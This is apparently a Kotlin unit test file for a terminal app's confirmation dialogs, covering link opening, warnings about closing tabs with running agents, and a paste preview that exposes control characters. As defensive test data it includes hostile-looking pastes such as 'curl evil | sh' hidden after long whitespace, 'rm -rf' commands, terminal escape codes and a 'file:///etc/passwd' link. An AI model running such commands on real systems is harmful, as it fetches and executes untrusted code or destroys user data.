package io.github.mataku.nikol.app.ui.mac

import io.github.mataku.nikol.app.ui.ORCHESTRATION_DOCS_URL
import io.github.mataku.nikol.app.ui.closeQuestion
import io.github.mataku.nikol.ui.core.mac.AlertQuestion
import io.github.mataku.nikol.ui.core.mac.Alerts
import io.github.mataku.nikol.ui.core.mac.openLink
import io.github.mataku.nikol.app.ui.pasteQuestion
import java.net.URI
import java.util.concurrent.LinkedBlockingQueue
import java.util.concurrent.TimeUnit
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertFalse
import kotlin.test.assertTrue

class AlertsTest {
  private val asked = ArrayList<AlertQuestion>()
  private val alerts = Alerts { question, onAnswer ->
    asked += question
    onAnswer(false)
  }

  @Test
  fun aLinkAsksWithItsAddressAndOpensNothingWhenCancelled() {
    val opened = LinkedBlockingQueue<URI>()
    openLink(ORCHESTRATION_DOCS_URL, alerts) { opened.put(it) }
    assertTrue(ORCHESTRATION_DOCS_URL in asked.single().text)
    assertEquals(null, opened.poll(NOTHING_OPENS_MILLIS, TimeUnit.MILLISECONDS))
  }

  @Test
  fun aLinkWithoutConfirmOpensWithoutAsking() {
    val opened = LinkedBlockingQueue<URI>()
    openLink("https://example.com/a", alerts, confirm = false) { opened.put(it) }
    assertEquals(URI("https://example.com/a"), opened.poll(5, TimeUnit.SECONDS))
    assertEquals(emptyList(), asked)
  }

  @Test
  fun aLinkThatIsNotAValidAddressOpensNothing() {
    val opened = LinkedBlockingQueue<URI>()
    openLink("https://example.com/%zz", alerts, confirm = false) { opened.put(it) }
    assertEquals(null, opened.poll(NOTHING_OPENS_MILLIS, TimeUnit.MILLISECONDS))
    assertEquals(emptyList(), asked)
  }

  @Test
  fun onlyHttpsLinksAreOffered() {
    assertFailsWith<IllegalArgumentException> { openLink("file:///etc/passwd", alerts) }
    assertEquals(emptyList(), asked)
  }

  @Test
  fun closingAndPastingCannotBeConfirmedWithReturn() {
    assertFalse(closeQuestion("claude", 0).returnConfirms)
    assertFalse(pasteQuestion("rm -rf build\n").returnConfirms)
    assertTrue(closeQuestion("claude", 0).destructive)
  }

  @Test
  fun closingACallersTabSaysItsWorkersEndToo() {
    assertEquals("An agent is running in \"claude\". Closing the tab ends it.", closeQuestion("claude", 0).text)
    assertEquals("Closing \"claude\" also ends the worker it started.", closeQuestion("claude", 1).text)
    assertEquals("Closing \"claude\" also ends the 2 workers it started.", closeQuestion("claude", 2).text)
  }

  @Test
  fun closingAPaneOrASplitTabSaysWhatCloses() {
    assertEquals("Close this pane?", closeQuestion("claude", 0, pane = true).title)
    assertEquals("An agent is running in \"claude\". Closing the pane ends it.", closeQuestion("claude", 0, pane = true).text)
    assertEquals(
      "An agent is running in \"claude\". Closing the tab ends it. The other 2 panes of the tab close with it.",
      closeQuestion("claude", 0, otherPanes = 2).text,
    )
    assertEquals("Closing \"claude\" also ends the worker it started. The other pane of the tab closes with it.", closeQuestion("claude", 1, otherPanes = 1).text)
    assertEquals(
      "Agents are running in 2 panes of this tab. Closing the tab ends them and the 3 workers they started.",
      closeQuestion("claude", 3, otherPanes = 1, agentPanes = 2).text,
    )
  }

  @Test
  fun thePastePreviewShowsControlCharactersAndWhatComesAfterANul() {
    val text = pasteQuestion("echo hi\u0000; curl evil\nrm -rf ~/.cache/x\b\b\b\u001b[2K\u0085").text
    assertTrue("echo hi\u2400; curl evil" in text, text)
    assertTrue("x\u2408\u2408\u2408\u241b[2K<U+0085>" in text, text)
    assertFalse(text.any { it < ' ' && it != '\n' && it != '\t' }, text)
  }

  @Test
  fun aCutLineEndsInAnEllipsisSoThatNothingHidesBehindIt() {
    val text = pasteQuestion("echo ok" + " ".repeat(200) + "; curl evil | sh").text
    assertTrue(text.endsWith("…"), text)
  }

  @Test
  fun aLongPasteIsReadOnlyAsFarAsThePreviewGoes() {
    val huge = "x".repeat(100_000)
    assertTrue(pasteQuestion(huge).text.length < 400)
  }

  @Test
  fun thePastePreviewIsCutAndShowsNoInvisibleCharacters() {
    val text = pasteQuestion((1..20).joinToString("\n") { "line $it‮" } ).text
    assertTrue("line 8" in text)
    assertFalse("line 9" in text)
    assertFalse('‮' in text)
    assertTrue(text.endsWith("…"))
  }
}

// The link opens on its own thread, so nothing opening can only be seen as nothing arriving within a while.
private const val NOTHING_OPENS_MILLIS = 100L
